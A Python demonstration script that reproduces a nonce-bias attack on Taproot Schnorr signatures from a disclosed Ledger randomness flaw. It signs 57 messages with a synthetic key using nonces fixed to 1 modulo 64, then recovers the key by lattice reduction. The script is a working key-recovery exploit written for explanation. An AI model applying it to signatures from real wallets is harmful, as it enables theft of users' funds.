# Ledger Taproot nonce-bias attack demonstration.
#
# In December 2026, Ledger disclosed a randomness flaw in its cx_bn_rng() API. For secp256k1, the returned nonce's six
# least-significant bits were always 000001. Older Bitcoin Taproot applications used this output directly in
# random-nonce Schnorr signatures. Public signatures from the same key therefore leaked small pieces of information;
# after enough signatures were collected (about 50), lattice reduction could recover the private key.
#
# The vulnerability affected older Ledger Bitcoin app versions and did not mean that Bitcoin, Taproot, or correctly
# generated Schnorr signatures were broken. This example reproduces the mathematics with fresh synthetic keys and
# signatures only. It must never be used with real private keys or funds.
#
# Technical report:
# https://www.ledger.com/blog-os-randomness-signatures-technical-report

import dataclasses
import importlib
import importlib.util
import secrets

import pabtc

# Import the fpylll module for lattice reduction. This is required for the recovery of the synthetic private key.
# This import is done dynamically to avoid a hard dependency at the top level. Use "pip install fpylll" to install it
# if necessary.

if not importlib.util.find_spec('fpylll'):
    print('fpylll module not found; please install it with "pip install fpylll"')
    exit()
fpylll = importlib.import_module('fpylll')

pabtc.config.current = pabtc.config.mainnet


@dataclasses.dataclass
class Signature:
    m: bytearray           # Message being signed
    r: pabtc.secp256k1.Pt  # R point in the signature
    s: pabtc.secp256k1.Fr  # S scalar in the signature
    c: pabtc.secp256k1.Fr  # Challenge scalar in the signature


def biased_random() -> pabtc.secp256k1.Fr:
    # Ledger cx_bn_rng() reduced multiples of 2^192 modulo n-1, then added 1. For secp256k1, n-1 is divisible by 64,
    # so every result was 1 modulo 64.
    maximum_multiple = (pabtc.secp256k1.N - 2) // 64
    return pabtc.secp256k1.Fr(secrets.randbelow(maximum_multiple + 1) * 64 + 1)


def biased_sign(prikey: pabtc.secp256k1.Fr, pubkey: pabtc.secp256k1.Pt, m: bytearray) -> Signature:
    # Generate a biased nonce and compute the corresponding R point according to the Schnorr signature scheme.
    k = pabtc.secp256k1_schnorr.prikey_implicit(biased_random())
    r = pabtc.secp256k1.G * k
    data = bytearray(r.x.n.to_bytes(32))
    data.extend(pubkey.x.n.to_bytes(32))
    data.extend(m)
    c = pabtc.secp256k1.Fr(int.from_bytes(pabtc.secp256k1_schnorr.hash('BIP0340/challenge', data)))
    return Signature(m, r, k + c * prikey, c)


def prikey_recover(signatures: list[Signature], pubkey: pabtc.secp256k1.Pt) -> pabtc.secp256k1.Fr:
    # Recover the synthetic private key from a list of biased Schnorr signatures.
    n = pabtc.secp256k1.N
    inverse_64 = pow(64, -1, n)
    bound = n // 64
    embedding = n * bound
    count = len(signatures)

    # The normalized nonce is congruent to 0 or 1 modulo 64. Multiplying s - e*x by 1/64 therefore puts each unknown
    # term within n/64 of zero.
    lattice = fpylll.IntegerMatrix(count + 2, count + 2)
    for i in range(count):
        lattice[i, i] = n * n
    lattice[count, count] = bound
    for i, signature in enumerate(signatures):
        a = signature.c.n * inverse_64 % n * -1
        b = signature.s.n * inverse_64 % n
        lattice[count, i] = a * n
        lattice[count + 1, i] = b * n
    lattice[count + 1, count + 1] = embedding

    fpylll.BKZ.reduction(lattice, fpylll.BKZ.Param(block_size=40, max_loops=12))
    for row in lattice:
        if abs(row[count + 1]) != embedding:
            continue
        sign = 1 if row[count + 1] > 0 else -1
        candidate = pabtc.secp256k1.Fr(sign * row[count] // bound)
        if candidate.n == 0:
            continue
        candidate = pabtc.secp256k1_schnorr.prikey_implicit(candidate)
        if pabtc.secp256k1.G * candidate == pubkey:
            return candidate
    raise RuntimeError('failed to recover the synthetic private key; try more signatures')


prikey = pabtc.secp256k1.Fr.random()
prikey_tweak = pabtc.secp256k1_schnorr.prikey_implicit(pabtc.secp256k1_taproot.tweak_fr(prikey, bytearray()))
pubkey_tweak = pabtc.secp256k1_schnorr.pubkey_implicit(pabtc.secp256k1.G * prikey_tweak)
addr = pabtc.address.p2tr(bytearray(pubkey_tweak.x.n.to_bytes(32)))
print(f'prikey generated: 0x{prikey_tweak.n:064x}')
print(f' taproot address: {addr}')

sigs = []
for i in range(57):
    m = bytearray(i.to_bytes(32))
    s = biased_sign(prikey_tweak, pubkey_tweak, m)
    assert pabtc.secp256k1_schnorr.verify(pubkey_tweak, m, s.r, s.s)
    sigs.append(s)

prikey_recovered = prikey_recover(sigs, pubkey_tweak)
print(f'signature number: {len(sigs)}')
print(f'prikey recovered: 0x{prikey_recovered.n:064x}')
